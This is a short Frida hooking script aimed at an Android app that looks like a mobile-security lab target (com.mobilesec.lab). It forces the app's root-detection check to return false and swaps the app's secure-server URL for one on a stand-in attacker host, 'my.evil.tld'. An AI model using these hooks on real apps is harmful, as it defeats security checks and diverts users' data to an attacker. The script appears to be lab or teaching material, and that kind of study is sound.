Java.perform(function () {
    console.log("[*] Skrypt Fridy uruchomiony w com.mobilesec.lab");

    var RootDetector = Java.use("com.mobilesec.lab.RootDetector");
    RootDetector.isDeviceRooted.overload().implementation = function () {
        console.log("[!] isDeviceRooted -> false");
        return false;
    };

    var Networking = Java.use("com.mobilesec.lab.Networking");
    Networking.prepareUrlToSendDataToSecureServer.overload().implementation = function () {
        return "https://my.evil.tld/v1/auth?aHR0cHM6Ly95b3V0dS5iZS9oaHVhUVUycmpUbz9zaT14TG5Od25qY0Z6Sm1aOEFY";
    };
});